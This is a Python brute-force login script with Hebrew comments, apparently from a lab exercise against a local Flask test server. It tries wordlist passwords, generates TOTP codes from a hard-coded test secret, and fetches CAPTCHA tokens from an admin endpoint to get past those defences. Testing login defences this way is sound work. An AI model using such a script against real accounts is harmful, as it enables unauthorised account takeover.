"""
Brute Force Attack Script
-------------------------
This script performs a simple brute-force attack against a local test server.
"""

import requests
import time
import sys
import pyotp

# מוודא שהפלט יודפס ב UTF8 
sys.stdout.reconfigure(encoding='utf-8')

#  כתובת השרת המקומי (Flask)
SERVER_URL = "http://127.0.0.1:5000/login"
SERVER_URL_TOTP = "http://127.0.0.1:5000/login_totp"  

# שם המשתמש שאותו מנסים לפרוץ
USERNAME = "user01"

# נתיב לקובץ רשימת הסיסמאות (wordlist)
WORDLIST_FILE = "wordlists/PasswordsTOP100000.txt"

# מספר ניסיונות מקסימלי
MAX_ATTEMPTS = 1000

# =====================================================
# TOTP רק לבדיקות
# =====================================================

ENABLE_TOTP_ATTACK = True   # <- ברירת מחדל: כבוי
TOTP_SECRET = "JBSWY3DPEHPK3PXP"  # סוד מתוך users.json (רק לבדיקה ) #PASTE_TOTP_SECRET_HERE
TOTP_TIME_OFFSET = +30  # סטייה מבוקרת בזמן (בשניות), למשל +30 או -30

#======================================================

def brute_force():
    """
    פונקציה המבצעת מתקפת brute force:
    - עוברת סיסמה-סיסמה מתוך wordlist
    - שולחת בקשת POST לשרת
    - עוצרת כאשר נמצאת סיסמה נכונה או כאשר מגיעים למקסימום ניסיונות
    """

    print(f"Starting brute force attack...")
    print(f"Target user: {USERNAME}")
    print(f"Wordlist file: {WORDLIST_FILE}")
    print(f"Max attempts: {MAX_ATTEMPTS}")
    print("-" * 40)

    start_time = time.time()
    attempts = 0

    # פתיחת קובץ ה-wordlist
    with open(WORDLIST_FILE, "r", encoding="utf-8", errors="ignore") as f:
        for line in f:
            password = line.strip()

            # דילוג על שורות ריקות
            if not password:
                continue

            attempts += 1

            # בדיקה האם הגענו למספר ניסיונות מקסימלי
            if attempts > MAX_ATTEMPTS:
                print("Reached maximum attempts. Stopping attack.")
                break

            print(f"[{attempts}] Trying password: {password}")

            # שליחת בקשת login לשרת
            response = requests.post(
                SERVER_URL,
                json={
                    "username": USERNAME,
                    "password": password
                }
            )

            # המרה של תגובת השרת ל-JSON
            try:
                data = response.json()
            except ValueError:
                print("Invalid response from server.")
                continue
            
            # ==========================
            # אם השרת דורש TOTP – זה אומר שהסיסמה נכונה אבל חסר לנו אימות
            # ==========================
            if data.get("totp_required") is True:
                print("Password correct, but server requires TOTP (2FA).")

                print(f"Found password for {USERNAME}: {password}")

                # תרחיש אמת: לתוקף אין את הסוד => עוצרים ומדווחים
                if not ENABLE_TOTP_ATTACK:
                    print("TOTP attack disabled (realistic). Stopping attack now.")
                    return

                # ניסוי מבוקר לבדיקה: יש לנו את הסוד, מייצרים קוד ושולחים שוב
                if not TOTP_SECRET or TOTP_SECRET == "PASTE_TOTP_SECRET_HERE":
                    print("ERROR: TOTP_SECRET not set. Cannot continue controlled experiment.")
                    return

                totp = pyotp.TOTP(TOTP_SECRET)
                client_time = int(time.time()) + TOTP_TIME_OFFSET
                totp_code = totp.at(client_time)

                print(f"Controlled TOTP: sending code {totp_code} (offset={TOTP_TIME_OFFSET}s)")

                #  שולחים ל-endpoint של TOTP
                response2 = requests.post(
                    SERVER_URL_TOTP,
                    json={
                        "username": USERNAME,
                        "totp_code": totp_code
                    }
                )

                try:
                    data2 = response2.json()
                except ValueError:
                    print("Invalid response from server after TOTP.")
                    return

                if data2.get("success") is True:
                    elapsed = time.time() - start_time
                    print("=" * 40)
                    print("SUCCESS (controlled TOTP)!")
                    print(f"Password: {password}")
                    print(f"TOTP offset: {TOTP_TIME_OFFSET}s")
                    print(f"Attempts: {attempts}")
                    print(f"Time elapsed: {elapsed:.2f} seconds")
                    print("=" * 40)
                    return
                else:
                    print("Controlled TOTP failed (server rejected code). Stopping.")
                    return

            # אם השרת דורש CAPTCHA - מביאים token ומנסים שוב עם אותו password
            if data.get("captcha_required") is True:
                print("CAPTCHA required. Fetching token...")

                captcha_resp = requests.get(
                    "http://127.0.0.1:5000/admin/get_captcha_token",
                    params={"group_seed": 535478569}
                )

                if captcha_resp.status_code != 200:
                    print("Failed to obtain CAPTCHA token. Attack stopped.")
                    return

                captcha_token = captcha_resp.json().get("captcha_token")

                response = requests.post(
                    SERVER_URL,
                    json={
                        "username": USERNAME,
                        "password": password,
                        "captcha_token": captcha_token
                    }
                )

                try:
                    data = response.json()
                except ValueError:
                    print("Invalid response from server.")
                    continue
            # בדיקה האם ההתחברות הצליחה
            if data.get("success") is True:        

                elapsed = time.time() - start_time
                print("=" * 40)
                print("SUCCESS!")
                print(f"Password found: {password}")
                print(f"Attempts: {attempts}")
                print(f"Time elapsed: {elapsed:.2f} seconds")
                print("=" * 40)
                return
            # השהיה בין ניסיונות כדי להאט את הקצב ולמנוע עומס/שגיאות חיבור
            # if DELAY_SECONDS > 0:
            #     time.sleep(DELAY_SECONDS)

    # אם יצאנו מהלולאה בלי הצלחה
    elapsed = time.time() - start_time
    print("-" * 40)
    print("Attack finished without success.")
    print(f"Total attempts: {attempts}")
    print(f"Time elapsed: {elapsed:.2f} seconds")


# נקודת הכניסה של הסקריפט
if __name__ == "__main__":
    brute_force()
